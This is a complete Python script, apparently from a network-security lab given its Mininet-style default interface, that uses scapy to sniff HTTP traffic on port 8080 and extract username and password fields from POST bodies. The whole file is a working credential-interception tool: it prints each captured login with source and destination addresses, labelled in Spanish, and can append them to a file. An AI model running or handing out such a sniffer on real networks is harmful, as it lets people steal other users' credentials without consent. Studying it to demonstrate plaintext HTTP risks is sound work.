"""
sniffer.py - Network sniffer that extracts HTTP credentials from captured traffic.

Listens for TCP packets on port 8080 that carry data (PSH+ACK flags) and
parses any HTTP POST body that contains 'username=' or 'password=' fields.
"""

import argparse
import os
import sys
from datetime import datetime

from scapy.all import IP, TCP, Raw, sniff


# Scapy BPF filter: port 8080, only data packets (PSH or ACK with payload)
BPF_FILTER = "tcp port 8080 and (tcp[tcpflags] & (tcp-push|tcp-ack) != 0)"

output_file = None  # Set from CLI args
verbose     = False


# ---------------------------------------------------------------------------
# Packet callback
# ---------------------------------------------------------------------------

def packet_callback(pkt) -> None:
    """
    Process each captured packet.
    Looks for HTTP POST bodies containing credential field names.
    """
    if not pkt.haslayer(Raw):
        return  # No payload – skip

    try:
        payload = pkt[Raw].load.decode("utf-8", errors="replace")
    except Exception:
        return

    if verbose:
        ts = datetime.now().strftime("%H:%M:%S")
        src = pkt[IP].src if pkt.haslayer(IP) else "?"
        dst = pkt[IP].dst if pkt.haslayer(IP) else "?"
        print(f"[{ts}] Packet {src} → {dst} | {len(payload)} bytes")

    # Only care about payloads that look like form data
    if "username=" not in payload and "password=" not in payload:
        return

    _extract_and_display(pkt, payload)


def _extract_and_display(pkt, payload: str) -> None:
    """Parse URL-encoded form fields and display/save captured credentials."""
    from urllib.parse import parse_qs

    ts  = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    src = pkt[IP].src if pkt.haslayer(IP) else "unknown"
    dst = pkt[IP].dst if pkt.haslayer(IP) else "unknown"

    # The payload starts after the blank line that separates headers from body
    body = payload.split("\r\n\r\n", 1)[-1].strip()
    params = parse_qs(body)

    username = params.get("username", ["<not found>"])[0]
    password = params.get("password", ["<not found>"])[0]

    record = (
        f"\n{'=' * 65}\n"
        f"  [CREDENCIAL INTERCEPTADA]\n"
        f"  Timestamp : {ts}\n"
        f"  Origen    : {src}\n"
        f"  Destino   : {dst}\n"
        f"  Usuario   : {username}\n"
        f"  Contraseña: {password}\n"
        f"{'=' * 65}\n"
    )
    print(record)
    sys.stdout.flush()

    if output_file:
        with open(output_file, "a", encoding="utf-8") as f:
            f.write(record)


# ---------------------------------------------------------------------------
# CLI entry point
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    """Parse command-line arguments."""
    parser = argparse.ArgumentParser(
        description="HTTP credential sniffer – captures POST data on port 8080."
    )
    parser.add_argument("--interface", "-i", default="h2-eth0",
                        help="Network interface to sniff on (default: h2-eth0)")
    parser.add_argument("--output", "-o", default=None,
                        help="Optional file path to save captured credentials")
    parser.add_argument("--verbose", "-v", action="store_true",
                        help="Print every captured packet, not just credentials")
    return parser.parse_args()


if __name__ == "__main__":
    if os.geteuid() != 0:
        sys.exit("[ERROR] This script must be run as root (sudo).")

    args = parse_args()
    output_file = args.output
    verbose     = args.verbose

    print(f"[*] Sniffing on interface: {args.interface}")
    print(f"[*] Filter: {BPF_FILTER}")
    if output_file:
        print(f"[*] Saving credentials to: {output_file}")
    print("[*] Press Ctrl+C to stop.\n")

    try:
        sniff(
            iface=args.interface,
            filter=BPF_FILTER,
            prn=packet_callback,
            store=False,   # Do not accumulate packets in memory
        )
    except KeyboardInterrupt:
        print("\n[!] Sniffer stopped.")
